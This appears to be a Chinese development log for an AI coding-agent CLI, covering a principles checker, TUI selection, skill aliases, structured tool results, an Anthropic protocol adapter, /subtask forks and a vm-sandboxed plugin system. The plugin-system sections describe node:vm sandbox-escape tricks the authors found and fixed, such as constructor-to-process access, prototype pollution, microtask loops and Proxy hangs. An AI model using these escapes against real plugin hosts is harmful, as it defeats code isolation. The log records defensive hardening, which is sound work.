自主性与权限匹配、可观测/评估是运行前提）。原文只有立场、没有判据；本笔把它落成
`spec/agent-architecture-principles.md`（每条 = 原则 + 判据 + 本仓现状 + 反例 + 补齐条件），
并把**能机械判的**接进 `npm run check`。

**落地**：`scripts/check-principles.ts`（`npm run check:principles`，已进 `check` 链与闸注册表，
`MIN_注册表` 28 → 29）+ `packages/core/test/scripts/principles.test.ts`（13 条）。三条判定：

1. **协议收口**（原则一）：`packages/core/src` 里带引号的协议字面量（`'anthropic'` / `'openai'` …）只许出现在 `llm/`；
2. **未建清单双向穷尽**（原则三/四/五的记账承诺）：正文未建标记与「未建清单」表**恰好一一对应**，
   每行必须有触发条件（表格里的图例不算声明）；
3. **文档骨架**：五条原则标题齐、每条至少一条【闸】/【落地】判据、点名的 `spec/*.md` 不许是死链。

**闸红过（违规样本 → 变红）**：协议字面量写进 `agent/policy.ts` ⇒ exit 1 并点名 `policy.ts:1`；
合法夹具 ⇒ exit 0（已扫 201 个源文件 / 5 条原则 / 3 条记账）；受检面塌陷（只有 1 个源文件）⇒ exit 2；
注入「永远判无违规」的判定 ⇒ `selfTest` 报 `ok:false`。`check:gates` 复核 29 个闸三向穷尽 + 逐个真跑，全绿。

**边界（如实记）**：①不扫「主循环关键词」来判原则二——`scheduler.ts` 的注释与 `StepContext` 字段本来就有
overflow/compact 字样（那是信号通道，不是分支），关键词扫描必然误报；原则二的机械判据是
`check:architecture` 的层序闸。②只判**能机械判的**：短期凭证、出站白名单、prompt 版本指纹等仍是【未建】，
写在文档的未建清单里并各自带触发条件。

### `U-02` TUI 选中对齐 CC（产品层可复刻）　✅ 已完成（阶段 1 六项 + 阶段 2 折行位图）

**口径修正（2026-11-26 用户）**：「tui 是产品，而不是内核，只有内核不能照搬」。所以 **TUI / Web 属于产品层，
行为、交互、结构都允许对齐甚至复刻**；不能照搬的只有**内核**（事件真相 + fold、steps 调度器、DI、工具契约）。
`CLAUDE.md` 的红线已按这条改写。

**现状 vs CC（已核过源码）**：我们已有「自绘选中 + 松开保留 + 静默复制 + 双击选词 + 1002/1006 上报」；
CC 还多这些（都能在**当前的行模型**上做，不必先重写渲染层）：

1. **剪贴板三档** ✅：本机 macOS `native`（`pbcopy`）· **SSH ⇒ `osc52`**（一律——原生工具在 SSH 里写的是
   远端剪贴板）· 其他本地平台 `native-然后-osc52`（原生优先、OSC 52 兜底）。在 tmux 里包 DCS 直通。
   **如实记**：`ok` 只表示「序列已写进终端」，终端禁用 OSC 52 时剪贴板不会变（回执里写明了）。
2. **键盘扩展选区** ✅：`shift+方向键` 动焦锚不动（`←→` 跨行折返）· 有选区时 `PgUp/PgDn` **按页**扩 ·
   起选锚点 = 当前可见首行。
3. **拖到边缘自动滚** ✅（**不需要** CC 的滚出缓存：我们的 `row` 是绝对正文行号，滚动不改行号）。
4. **多击语义** ✅：双击选词 · **三击选行**（含行模式：继续拖按整行扩、键盘也按整行）·
   **双击后继续拖按词扩展**（`2f2f7dce`：锚记在词上、反向拖不丢词）。
5. **软换行合并** ✅（**阶段 2 后已精确**）：折行时产出**位图**（`spec/tui-render-layer.md`），
   给了位图就按它合（四条代价全解：硬换行不误合、代码框/表格不拼、英文按词折行也合、源软换行不合并）；
   不给位图仍回落「满宽」近似（老调用方零回归）。
6. **`NoSelect` 等价物** ✅：`不可选行` 谓词（工具**进行中**那一行不可选；终态 `✓`/`✗` 可选）。

**分阶段**：

- **阶段 1（本项主体，行为对齐）**：上面六条，在 `selection.ts` + `clipboard.ts` + `chrome.ts` 上做；
  纯函数可测（选区换算 / 软换行合并 / 滚出缓存 / OSC52 序列生成），剪贴板用注入的假写入器。
- **阶段 2（已落地为「折行位图」，不是换渲染层）**：原计划是换掉 ink（单元格缓冲 + 样式池 + 帧差分），
  两轮评审后收敛成**小得多的方案 A**——`spec/tui-render-layer.md` 定稿并实现（`f7b4aa1b` + `599da939`）：
  折行时产出位图、复制按位图合并。**B 方案（换渲染层）不做**，触发条件写死在 spec 里
  （出现「必须按格选中」或「样式池级合成」的真实需求才做）。

**结算**：六条行为差异全部落地，阶段 2 用位图解掉了那四条已知代价而**没有**付渲染层重写的账。
余下只有带触发条件的 B 方案（见 `spec/tui-render-layer.md`）。

### `K-01` 技能级 frontmatter ✅ 已完成（2026-11-26）

**缺口**：frontmatter 只读 `name`/`description`，技能没法声明行为：「还能用哪些名字调用」「加载后别再用这些工具」
「想挂哪些 hook」。

**落地**：`skill/fs-provider.ts` 的 `skillDeclarationsOf` + 注册表别名表 + `skill` 工具的加载结果。

| 键 | 程度 | 读者 |
|---|---|---|
| `aliases` / `alias` | **完整** | 注册表 `resolveName()` / `aliasesOf()`（`get(别名)` 走正名） |
| `disallowed-tools` / `disallowed_tools` | **声明面** | 加载结果里的硬性约束行（明写「policy 不替你拦」） |
| `hooks` / `hook` | **只解析与告知** | 加载结果明说「本版不执行」 |

**冲突都出声**：别名撞真名 ⇒ 别名不生效（真名优先）；两技能抢同一别名 ⇒ 先列者胜；别名等于自身 name ⇒ 丢掉。

**两条诚实边界**：①`disallowed-tools` **不由 policy 强制**——要按「当前激活技能」拦工具，就得有「激活态」
这种**会话域状态**（按原则 1 必须进事件日志：新事件类型 + fold 投影 + rewind/压缩读数面），那是独立的一刀；
本版给模型可见的硬性约束并写明「policy 不替你拦」。②`hooks` **不执行**——技能 hook 要真生效得改
`hooks/external.ts` 的装配面，同样依赖那份激活态。

**第一轮审查 4 个 P1**（已全修）：①**别名在白名单路径整体失效**（skill 工具的 `allowed` 与 `装配技能面` 的
allowlist 都只认正名 ⇒ 带白名单的档里用别名被误判「不在名单里」）→ 先 `resolveName` 再比、allowlist 也认别名；
②**通用层反向依赖**（`skillDeclarationsOf` 在 `fs-provider.ts`，工具层为读声明面得 import 它）→ 挪进
`skill/provider.ts` 契约层；③**别名不可发现**（listing 不显示）→ listing 渲染「（别名：…）」；
④**声明面对配置者静默 no-op** → 注册表 `list()` 时给 warn，并把「policy 不替你拦」**从模型上下文删掉**
（那句话等于教模型照用）。

**第二轮审查 1 个 P0 + 4 个 P1**（已全修）：P0 = **别名在档白名单（`narrowSkills` → 400）被拦死**——那才是
生产路径，第一版只改工具层（假绿）；P1 = allowlist 过滤读原始 metadata（绕过冲突裁决）· listing 与别名表两套真相 ·
spec 说「加载结果写 policy 不拦」与实现相反 · 「先列者胜」依赖 readdir 顺序（跨 FS flaky）。
收口：**别名表只留一份**（`别名表Of`，按 name 字典序 ⇒ 确定性），注册表 / `narrowSkills` / allowlist / listing 全走它，
被裁掉的别名逐条 warn。

**判据**：`skill.test.ts` K-01 段 **12 条** + `skill-tool.test.ts` **3 条** + `subagent-roles.test.ts` **2 条**（档白名单认别名）。
**变异验证 12 处**逐个变红后还原。

### `X-01` 工具结果 `data` 结构化 + 渲染器 ✅ 第一版已完成（2026-11-26）

**缺口**：工具结果只有 `output`（给模型的文本）。渲染层想显示「这活儿跑成什么样」只能**猜文本**——
`bash` 卡铺 stdout 第一行（常是空行/噪音），`grep` 卡铺一行命中而不是「命中 12 处 / 5 个文件」。

**spec 先行**：`spec/tool-result-data.md`（用户故事 + AC-1..AC-7 + 6 条决策 + 3 条「不做」+ 边界）。

**web 侧接线（2026-11-29）**：第一版只接了 TUI。补齐三层——投影层 `buildThread` 在 `tool/result` 处
同时抄 `data` 与 `摘要`（`摘要` 由内核 `数据摘要简短` 算，不带 path/pattern，因工具行已有 target）；
契约层 `ThreadToolCallData` 加 `data?`/`摘要?`；渲染层工具行画 `.tool-digest`，页面**不**从 `data` 反推形状。
`数据摘要`/`字节文本` 搬到内核单点（`agent/tool-data-summary.ts`），CLI 只转出，TUI 行为逐字不变。
判据：`thread.test.ts` 2 条（AC-6/7 投影）、`toolDigest.test.ts` 3 条（渲**真实工具行**：有摘要就画、
只有 data 不画、转发函数不猜）、`tool-data-summary.test.ts` 2 条（两套口径）；变异：删掉画摘要的 JSX ⇒ AC-6 变红。

**落地**：

- 契约：`tool/result.data?: unknown`（**可选**、**不喂 LLM**、**与 `output` 分开**——output 过结果预算，
  结构化事实不该被字数改写，与 `exitSemantics`/`falseGreen`/`unchanged` 同一条理由）；
  `ToolOutcome.success.data` → `ToolCallResult.data` → 事件（**被后置钩子拦成 error 时丢掉**，与另三条同纪律）。
- 工具：`bash`（`{code, lines}`）· `read`（`{path, bytes, lines, partial?}`）·
  `grep`（`{pattern, hits, files, truncated?}`）；其余工具**不给**（不为了统一而编造结构）。
- 渲染：`cli/src/tui/tool-data.ts` 的 `数据摘要(data)`（纯函数，**认不出就 `undefined`** ⇒ 回落文本）；
  工具卡有摘要就先铺 `· exit 0 · 42 行输出` 一行，正文折行行为**不变**。

**第一轮审查 5 个 P1**（已全修）：①`read.data.bytes` 用重编码长度 ≠ 磁盘字节数（**带 BOM / 非 UTF-8
全报错**）→ 改用 `字节.length`；②`partial` 任何窗口读都恒标「片段」、`lines` 是全文行数却与「片段」并排、
**截断信封路径完全没有 data** → 只有「真片段」才标、截断信封也带 data；③spec 与实现分叉（`read` 该是
`partial` 不是 `truncated`，`bash` 从未产出 `truncated`）→ spec 按实现改；④「后置钩子拦成 error 时 data 丢掉」
**无判据**（形参是死的）→ 补一条真 `postExecute` block 用例；⑤AC-2 判据只搜 `"bytes"`（bash/grep 泄漏会假绿）
→ 同时搜 `"data"` / `"lines"`。

**第二轮审查 3 个 P1**（已全修）：①**bash 否定退出码出口没有 data**（`grep -q`/`diff`/`test` 那些最常见的
「答案是『没有』」反而没摘要）→ 补上；②`lines` 把 `sandboxNotes`/备份说明算进去了、零输出报 1 行 →
新增 `输出行数()`（基于 `renderOutput` 原文，结尾换行不算多一行）；③判据是假阴性（`grep.files` 用 `>=`、
`lines` 用 `>=`、没测展开态）→ 改成**精确值** + 补展开态用例。

**判据**：`packages/core/test/agent/tool-result-data.test.ts` **11 条**（三工具形状 / `data` 进事件可读回 /
**不进 to-llm**（三个键）/ **拦截时丢掉** / BOM 字节数 / `partial` 三态）+ `packages/cli/test/tui-tool-data.test.ts`
**8 条**。**变异验证 12 处**逐个变红后还原：三工具的 `data` 改名（各自红）· 摘要认不出也硬编 · 工具卡忽略摘要 ·
拦截时仍留 data · bytes 用重编码长度 · partial 恒真/恒假 · 否定退出码不给 data · lines 用展示正文 ·
`grep.files` 用命中数 · 展开态丢摘要。

**如实记的边界**：①**web 未接**（工具卡仍按 `preview` 渲染，接 `data` 要另开一刀：`/live` 帧形状 + 组件）；
②`data` 是 `unknown`、**不做 zod 形状校验**（错误形状由渲染层兜——加 zod 会让「加一个字段」变成契约迁移，
   而读者只有像素）；③只给三件工具，其余卡片与改动前**逐字一致**（能力没铺开，不是行为退化）。

### `X-02` 多协议传输：Anthropic Messages ✅ 第一版已完成（2026-11-26）

**重估依据**（原裁定写着触发条件，不是拍脑袋翻案）：2026-10-14 那版「不做」写清了重估条件——
「真出现**只能用原生协议才够得到**的模型……那时先量『兼容面到底丢了什么』，再决定是加一层适配还是只补一个字段」。
条件到了，**先量再决定**（spec 里那张七行表）：端点 / 鉴权头 / system 位置 / 工具调用形状 / 工具结果形状 /
流式事件 / `max_tokens` 必填 —— **七行没有一行是「补一个字段」能解决的** ⇒ 加翻译层。

**落地**：`packages/core/src/llm/protocol-anthropic.ts`（**纯函数**翻译层）+ `DALUO_LLM_PROTOCOL=anthropic`
（缺省 `openai`，**不设这个键时请求逐字节不变**）。

**「不养两条真相」的落点**：只翻译**三处形状**（请求体 / 响应体 / 流式事件），
重试、超时、模型 fallback、错误分类、idle watchdog、usage 口径**全留在 `client.ts` 一份**；
两条协议**必须**产出同一个 `LlmResponse`（`stop_reason`→`finishReason`、`input/output_tokens`→`prompt/completionTokens`）。
这正是原裁定里最成立的那半条——**被推翻了「不做」，没被推翻「不做两套」**。

**两轮 Claude Code 独立审查（1 个 P0 + 5 个 P1）**：
- P0：anthropic 分支在 `fetchOnce` 里**直接 return**，绕过了非 2xx 处置 ⇒ 429/5xx **不会被重试**、
  `prompt is too long` 也不会被识别成溢出。修：只分叉「请求是什么」，`doFetch` 与非 2xx 处置两条协议共用。
- P1：①`toolChoice` 未翻译（本仓压缩摘要用 `none` 结构性禁工具 ⇒ anthropic 下变成「许用」，**语义反转**）
  → 映射 `none/auto/required`（**`required → any`**）；②结构化输出档在 anthropic 下**静默降级**（假成功）
  → fail loud 并指明出口；③压缩投影**以助手摘要开头**，Anthropic 要求首条 user → 补一个最小 user 轮；
  ④`resolveLlmEnv` 漏 `DALUO_LLM_PROTOCOL`（该函数自己写着「漏一个键那个旋钮就是空壳」）⇒ TUI 切模型会
  静默丢协议；⑤空 text 块未过滤；⑥流式 tool_use 接线与非 SSE 回退**无端到端判据**。

**第三轮 P1**：`max_tokens` 缺省 8192 **没夹紧** ⇒ 对「最大输出 < 8192 / 小上下文」模型是**开箱 400**，
且不命中溢出分类、不重试——那一步直接打穿用户故事。修：缺省降到 **4096**，且一律夹进已知窗口
（`anthropicMaxTokens`：不超过 `contextWindowTokens` 的一成，不知道窗口就不夹）。

**判据**：`packages/core/test/llm/protocol-anthropic.test.ts` **33 条**（请求形状 6 / 非 2xx 与工具选择 2 /
消息翻译 9 / 响应解析 4 / 流式翻译 3 / **LlmClient 真接线 7**——真发 `/messages`、真吃 SSE（含 tool_use）、
非 SSE 回退、`listModels` 如实拒绝、结构化档 fail loud、缺省仍走 OpenAI 面）+
`packages/cli/test/user-config.test.ts` **3 条**（协议走凭证同链）。
**变异验证 15 处**逐个变红后还原：端点改回 `/chat/completions` · 少 `x-api-key` · system 不抽出 ·
`tool_result` 挂 assistant · `stop_reason` 不映射 · 流式不认 `message_stop` · `listModels` 不拒 · `max_tokens` 漏 ·
非 2xx 被绕过 · `toolChoice` 不翻译 · 首条助手不补 user · 结构化输出静默降级 · 连续同角色不合并 ·
图片不拆 · 空 text 不丢 · 流式 tool_use 不接聚合器 · resolveLlmEnv 漏协议 · **`max_tokens` 不夹紧**。

**如实记的边界**：①**没连过真的 Anthropic 端点**（本机无该部署凭证）——判据用假 fetch + 真形状样本，
这是「能跑」与「跑过」的差别；②**OpenAI Responses 协议未做**（没有触发条件，不铺空壳）；
③`thinking` 内容块**不收**（本仓思维链只有 `reasoning_content` 一个来源，收它要回答「进不进日志」）；
④Anthropic 的 prompt caching 断点（`cache_control`）未接；⑤工具参数不是合法 JSON 时塞 `{__raw:原文}`
——那是我们的选择，不是协议要求。

### `X-04` `/subtask`：把当前对话派给后台 fork ✅ 第一版已完成（2026-11-26）

**缺口**：想「试试另一条路」得 `/exit` → `daluo session fork` → `daluo chat --resume`，三步且打断手头的事。
零件全都在（`forkSession` / `AgentRunner` / 事件日志），缺的只是一条把它们压成一行、**不污染主线**的入口。

**spec 先行**：`spec/subtask.md`（用户故事 + AC-1..AC-5 + 5 条决策 + 4 条「不做」+ 边界），已进场景闸。

**落地**：`packages/cli/src/subtask.ts`（`createSubtaskBoard` + `生产子任务依赖`）+ `/subtask` 注册在 CLI 装配处。

| 子命令 | 行为 |
|---|---|
| `/subtask <要做的事>` | **先 fork 再跑**（顺序不可换：fork 失败就什么都不该发生），返回会话 id + 日志路径 |
| `/subtask list` | 本**进程**派过的（状态机 `running → done/failed/stopped` + 结局一句话） |
| `/subtask stop <id>` | 真发 abort；停不了（不存在/已结束/无通道）**各给一句人话** |

**三条纪律**：①**fork 是唯一真相路径**——不新增事件类型、不开第二份状态，子任务进度/结果就是它自己那份
会话日志（`daluo log` / `--resume` 都能看）；②登记表是**进程内运行态**（原则 1 豁免：不 fold、不落盘、
不参与压缩），重启后为空**是对的**；③失败与「停不了」都要说清，不假装成功。

**第一轮审查 1 个 P0 + 6 个 P1**（已全修）：P0 = **真 runner 被 abort 时是正常 resolve**，只在成功分支判
「done」会把被叫停的任务记成「已完成」（结局还是半截回复）；P1 = ①fork **不带 `atSeq`** 会复制半截
tool-call（Ctrl-C 后 `/subtask` 必踩）→ 改用 `selfContainedBoundaries` 的最后一个、算不出就报错；
②`stop*` **前缀误判**（`/subtask stopover …` 被当停命令，任务静默不起）；③`收尾()` **从未接线** →
`finally` 里先停子任务再拆资源；④子任务**丢失主线一大半运行配置**（无自动压缩 / 丢人格与项目规范 /
不继承 `--resolve-unknown`）；⑤「run 正常返回」被当成「做完了」→ 把 `stopReason` 记进结局；
⑥「不继承提问通道」**不成立**（它们挂在共享 `decision` 上）→ 如实写进 spec 边界。
另补：`pricing` 必须与 `budget` 同传（缺则装配期抛错）、AC-2 的首行/截断终于有判据。

**判据**：`packages/cli/test/subtask.test.ts` **17 条**（先 fork 再跑 / fork 失败不跑 / 状态机与首行结局 /
失败可见 / 空表给可行动提示 / 停真中断 / 停不了的三种情形 / 命令三形态 / 没能力时不注册）。
**变异验证 10 处**逐个变红后还原：先跑再 fork · 失败静默 · 停不发 signal · 空表提示为空串 · 没能力也注册 ·
abort 后仍记完成 · 不显示停止原因 · stop 前缀误判 · 提示不截断 · **fork 不用自包含锚点**。
（`装配处少传 pricing` 这类**只在装配行**的改动仍不红——那一段没有 e2e，如实记在 spec 边界。）

**如实记的边界**：①**子任务与主线共享工作目录**（fork 只分叉对话，不分叉工作区；要隔离就叠 `worktree`）；
②进程退出子任务被中断（`收尾()` 尽力 abort，不是跨进程续跑）；③**只有 CLI 面**（Web 没有「当前 chat 进程」）；
④**没有 e2e**（真 CLI 进程里敲 `/subtask` 再核新会话日志）——判据在宿主层，真实 fork+runner 的接线目前只由
类型与装配处保证。

### `X-03` 插件 mods：声明式状态带 ✅ 第一版已完成（2026-11-26）

**参考**：wave 的 `docs/specs/ecosystem/plugin-mods.md`（TSX 编译 + 元素树 + 三端渲染 + 交互 + 定时器 +
外部进程）。本仓**只取最小子集**：只读状态带、只收 CJS、`node:vm` 沙箱、元素只有 `Box`/`Text`。

**spec 先行**：`spec/mods.md`（用户故事 + AC-1..AC-4 + 6 条决策 + 5 条「不做」+ 边界），已进场景闸。

**落地**：`packages/cli/src/mods/{tree,sandbox,store,loader}.ts` + `frame.ts`/`app.ts`/`tui.ts` 接线。

| 件 | 做什么 |
|---|---|
| `tree.ts` | 元素树是**纯数据**；`Box`/`Text` 闭集 + 点名校验（不认识 / 缺字段 / 超长 / 超深 / 超节点数） |
| `sandbox.ts` | `node:vm` 跑 mod；**能力面全在 context 内造**；删掉 `Promise`/定时器；三次跨入都过 timeout |
| `store.ts` | 状态带（**总行数封顶 2 行**，超了如实折叠）；快照引用稳定（Ink 要求） |
| `loader.ts` | `<configHome>/mods/*`（源码扩展名见 `MOD_SOURCE_EXTENSIONS`）；只 `register` 的算 mod；单个坏掉不拖垮别人且**留在面上** |

**两轮 Claude Code 独立审查（1 个 P0 + 4 个 P1，全部已修——其中两条是实测推翻了我自己的写法）**：
- **P0 高度预算**：`frameView` 无条件摞状态带，而消息区 `height`（滚动/翻页/命中）全按 `bodyHeight`
  算 ⇒ 装个 mod 版式全坏。修：`extraRows` 加状态带行数 + store 封顶 2 行 + frame 侧裁超宽行。
- **P1 宿主函数逃逸（实测）**：第一版把宿主的 `$.ui.设状态带` 直接放进 context ⇒
  `$.ui.设状态带.constructor('return process')()` 拿到**宿主 realm 的 `Function`**，`codeGeneration:false`
  管不着（探针实测返回 `process.version`）。修：**context 里只放 `{}`**，`$`/`Text`/`Box`/`console`/`module`
  全由 context 内的引导脚本创建，宿主只递字符串。
- **P1 微任务逃逸（实测）**：`vm` 的 timeout 只掐同步段，`Promise.resolve().then(() => while(true){})`
  把死循环送到 timeout 之外（探针：`runInContext` 0ms 返回、进程 500ms 后仍未退出）⇒ 删掉
  `Promise`/`queueMicrotask`/定时器（一期本来就没有异步能力）。
- **P1 `statSync` 未包裹**：悬空软链/竞态会让整个 TUI 起不来 ⇒ 包进逐文件 try + TUI 侧兜底。
- **P1 名不副实**：spec 说「拉取式、每次现算」，但一期**加载后不可更新**（无异步、无回调通道）⇒
  spec 决策 4′ 改成如实口径「**加载时一次快照**」，用户故事跟着改成「开局就该看见的东西」。

**判据**：共 **149 条**（含桌面构建防回归 2 条），按面拆开——`packages/core/test/agent/mods-tool-call.test.ts` **4 条**（观察 / deny / 非 deny / 大与循环 input 摘要）
`packages/core/test/mods-packages.test.ts` **2 条**（manifest 解析/越界）
`packages/core/test/mods-plugin.test.ts` **3 条**（ctx.mods 同步/异步/幂等 + dispose 清定时器）
`packages/core/test/mods.test.ts` **87 条**（沙箱 3 / 树校验 3 / 非交互元素 6 / 交互 13 / 表单 4 / 媒体 2 / 钩子 7 /
加载与状态带 4 / `ModManager` 4 / 编译 5 / 审查回归 9 / 微任务 2 / 宿主逃逸 6）、
`packages/cli/test/mods.test.ts` **8 条**（frame / 位置 / 高度预算 / 超宽裁剪 / TUI 面板 2）、
`packages/cli/test/mod-pane.test.ts` **12 条**（行/key / 折叠 / 内部空行 / Text 空行 / Input+Select 草稿 / 编辑辅助 / 选中循环 / 多行与 row 按钮 / Progress / 接线 / session.start）、
`packages/server/test/mods.test.ts` **8 条**（装上 / 空目录 / decision ctx service / handle.close 清定时器 / 惰性 dispose / 惰性不读盘 / 坏 mod 留面上）、
`packages/server/test/chat-mods.test.ts` **4 条**（每会话一次 / 跨 root / 抛错不跳 turn / 不影响 chat）
`packages/server/test/mods-routes.test.ts` **5 条**（401 / 空目录 / 有树+revision / 坏 mod / 面板 Button press）、
`packages/web/test/modBand.test.ts` **13 条**（row / token+hex+bold / Progress+Code+Link / 带与面板分离 / 面板空/多块 / Input+Select / Svg+Markdown / 带 2 行封顶 / 缺 panes 兼容 / ⚠ 与空帧）、
`packages/web/test/dockTabLayout.test.ts` **1 条**（页签横排不换行）。
**变异验证 9 处**逐个变红后还原：沙箱给 process · 不包 runInContext（**形态是挂住**，已实测）·
恢复宿主函数注入（无效变异，bootstrap 会覆盖）· 不认识元素放行 · 坏 mod 不上面 · 纯工具算 mod ·
状态带挪到输入区之后 · 快照每次新引用 · 高度预算不算状态带 · 不裁超宽。

**如实记的边界**：①**不是安全边界**（进程内 `vm`，恶意 mod 仍能做一堆事）；②**只收 CJS**（`.mjs` 的
`export` 明确报错）；③**只同步、只在加载时报一次**（没有活读数——要「后台 3 个任务在跑」得先有子进程隔离）；
④**无热重载**（改 mod 要重启）；⑤**同步加载**拖慢启动（坏 mod 多时最坏 N×~200ms）；⑥**没有 e2e**
（没有「真 CLI + 真终端」那条；`tui.ts` 接线只由类型与装配处保证）；⑦不做交互元素/事件钩子/多 surface。

**演进（2026-11-30）：加载器下沉 core，TUI 与桌面端共用**
- `packages/core/src/mods/{tree,sandbox,store,loader}.ts` 由 `packages/cli/src/mods` 搬来，新增
  `manager.ts`（`createModManager`，**永不抛**：坏目录 / 读不了都退化成「没有 mod」），从 core 策展导出。
- CLI 的 `tui.ts` 改用它；server 的 `DaluoFetchHandle.mods` **惰性**持有（`<configHome>/mods`，与 CLI 同一约定），
  没访问不读盘。桌面端（Electron 进程内 server）因此与 TUI 共用同一份加载 / 校验 / 限额。
- 判据：上述 31 条 + `check:spec-scenarios` 的 AC-5（两端看同一目录得到同样的 `装上` / 状态带行）；
  惰性用「把 `mods` 做成文件，访问后才出现『目录读不了』」探针钉住。
- 如实边界：桌面端**渲染**未做（下一步 `web-rpc` / `web-renderer`）；不做 IDE；无热重载；无桌面窗口 e2e。

**演进（2026-11-30）：TSX / TS / ESM 编译（AC-6）**
- `packages/core/src/mods/compile.ts`：esbuild `transformSync` **逐文件**（不打包）、classic JSX pragma
  `__daluo.h` / `__daluo.Fragment`、`format: 'cjs'`（`.mjs` 的 `export` 可用）；`packages/core` 增加运行时
  依赖 `esbuild`（装 core 即装好，不走「首次使用偷偷下载」）。
- 沙箱引导脚本在 context 内造 `__daluo.h/Fragment`（宿主仍然只递字符串，逃逸面不变）；
  编译失败按「这个 mod 坏了」处理（`⚠` 行 + 不拖垮别人）。
- 判据：core 26 条里的编译 4 条（TSX 树 / ESM / TS 类型剥离 / 编译失败隔离）+ loader `.tsx` 端到端；
  `check:spec-scenarios` 的 AC-6 钉住。
- 如实边界：**只做单文件**，相对 `import './lib.js'` 不递归编译、沙箱没有 require 解析器（下一刀）。

**演进（2026-11-30）：桌面端渲染第一刀（`GET /mods` + `ModBand`，AC-7）**
- 协议：拉取式 `GET /mods` → `{ revision, items:[{id,tree}], failed:[{id,reason}] }`，`auth: 'cookie'`；
  `revision` 由 store 每次变化 +1；树**不进事件流**（进程内运行态）。
- server：`packages/server/src/mods-routes.ts`（路由）+ `mods.ts` 的惰性 manager；没有 cookie ⇒ 401。
- web：`packages/web/src/components/ModBand.tsx` 挂在 `ConversationView` 的输入卡上方（`PluginSlot` 之前），
  纯渲染 `Box`/`Text`，坏 mod 画 `⚠` 行；空帧不占位。
- 判据：server 路由 4 条 + web 渲染 3 条；`check:spec-scenarios` AC-7。
- **红证（规则必红过）**：先只加 AC-7、不扩绑定 ⇒ `✗ AC-7 没有任何测试引用` + `EXIT=1`；
  给两端测试标题加 `[AC-7]`、绑定扩到 5 个文件后 ⇒ `EXIT=0`。
- 如实边界：只做**输入框上方的带**；右侧面板、交互回传、状态行未做。

**对抗审查收口（2026-11-30，subagent adv-mods-batch-1：2 P0 + 4 P1 + 6 P2）**
- **P0-1 桌面宿主启动即崩**：esbuild 的 CJS API 被 inline 进 ESM `host.mjs` ⇒
  `Dynamic require of "fs" is not supported`。修：`scripts/build-desktop.ts` 把 `esbuild` / `@esbuild/*`
  设 external，并把 `node_modules/esbuild` + 平台包复制到 `dist/node_modules/`（打包态随 `cp(产物, app)` 带上）。
  验证：`npm run desktop:build` 后 `node --input-type=module -e "import('./packages/desktop/dist/host.mjs')"`
  返回 `createDesktopHost,桌面请求`（不再是 Dynamic require）。防回归：`packages/desktop/test/esbuild-external.test.ts`。
- **P0-2 沙箱两条一行逃逸（实测）**：①`__on` 是宿主函数 ⇒ `on.constructor("return process")()`；
  ②校验树对 context 数组调 `.map(宿主回调)` ⇒ 污染 `Array.prototype.map` 拿宿主 `process`。
  修：`__on` 移到引导脚本（context 内造）；`校验树` 改下标循环。新增两条负向探针（宿主值绝不被读到）。
- **P1-1 AC-5 只测一端**：server 测试里加同目录 `createModManager` 逐项比对；AC 措辞改成可验证的
  「都经 core 的 createModManager」。
- **P1-2 AC-6 的 `.ts` 没测到**：TS 测试改用真 `.ts`（无 JSX）；补 `.ts` / `.mjs` 的 loader 端到端。
- **P1-3 编译错误带换行撑破 2 行封顶**：loader 把原因归一成单行（300 字截断）；补 3 个坏 `.tsx` 的
  快照判据（无换行、≤ 2+1 行）。
- **P1-4 「永不抛」漏洞**：manager 内所有日志调用包 try/catch；TUI 恢复外层 try（`userConfigDir()` 也包住）。
- **P2 已修**：`export default register` 点名报坏（不再静默跳过）；`.ts/.js/.mjs` 写 JSX 会编译失败（spec 写明）；
  文档漂移（loader/sandbox/compile/index/server mods.ts/spec 决策 1）已校。
- **复核新增 P1（21e299b0 后）**：宿主在 `runInContext` 之外读 context 的 `length` getter / 迭代器会被挂死
  （Proxy length 死循环、污染 `Array.prototype[Symbol.iterator]`，实测 EXIT=124）。修：register 探测与调用、
  日志搬运、树导出、序列化**整段进一次带 timeout 的 runInContext**，宿主只接 JSON 字符串再 parse；
  `校验树` 只面对宿主对象。新增 2 条挂死探针（各 <3s 返回、宿主不挂）。
- **复核新增 P2 已修**：`export default helper` 不再误伤纯工具模块（只在 default 名 `register` 时报坏）；
  CJS `module.exports = function register` 支持；TUI catch 补 stderr（不再静默吞配置错误）；
  build-desktop 缺 esbuild/平台包直接 throw（不再产出启动即坏的 app）。
- **非交互元素（AC-8，2026-11-30）**：树新增 `Progress` / `Code` / `Link`；限额抬到 wave 量级
  （节点 2000 / 深度 24 / 文本 100k / Link 2048）。`Link` 只许 https 与本地回环；`Code.format` 只认 diff。
  Web 渲染器画出进度条 / 代码块 / 外链；终端有文本回退。`树文本行` 按 `\n` 展开，`Code` 的多行不再绕过
  store 的 2 行封顶。判据：core 非交互 2 条 + web 1 条；`check:spec-scenarios` AC-8。
- **复核第二批 P2 已修**：CJS 函数导出只在函数名 `register` 时当 mod（`helper`/class 不再被以 `$` 调用）；
  register 抛错时 logs / 半成品树仍带回（收尾脚本内 try/catch 把 error 也放进 JSON）；
  收尾 JSON 加 2M 字符上限再 parse。
- **复核第三批 P1 已修**：`store` 不再 spread 整棵树的行（20 万行实测 RangeError → 改成只留封顶行数 +
  计数；`⚠` 优先于树，坏 mod 不再被挤掉）；`Link` 回环改 `new URL` 精确判 host（前缀 / userinfo / 子域
  绕过全拒，localhost:8080 与 [::1] 放行）；`Progress.label` / `Code.path` / `Link.label` / `Text.color`
  补字段上限；Web 的 label 换行与终端一致（`pre-wrap`）。
- **复核第四批 P2 已修**：状态带每个 mod 最多 1 行 + 跳过空行（吵闹 mod 不再挤掉别人）；
  折叠计数按「实际显示行数」算；Web 的 `Progress.valueText` / `Code.path` 补 `pre-wrap`；
  Code 多行 → store 封顶、valueText/language 字段上限补判据。
- **交互回传（AC-9，2026-11-30）**：`Button` 的 `onPress` 留在沙箱内，`跑mod` 返回可调用的 `实例`；
  `POST /mods/event` 触发 `press`，`GET /mods` 同时返回 `panes`；Web 把面板画在状态带之前，点击后
  重新拉取。判据：core 交互 3 条 + server 路由 1 条 + web 1 条；`check:spec-scenarios` AC-9。
  如实边界：只做 `Button`，`Input`/`Select`/焦点/键盘未做；TUI 仍只画状态带（面板下一刀）。
- **交互复核 P1 已修**：事件参数从「写 context 属性」改为**内联脚本字面量**（否则 mod 定义 setter
  死循环可在 timeout 外挂死宿主 / getter-only 让端点 500）；重复 `Button.key` 点名报坏；`revision`
  只在树真变化时 +1（面板更新不换带快照引用）；Button 空 label 拒绝；事件 key ≤128、先看 Content-Length；
  Web 缺 `panes` 向后兼容、band 里的 Button 也能点、`ok:false` 有 console.warn。
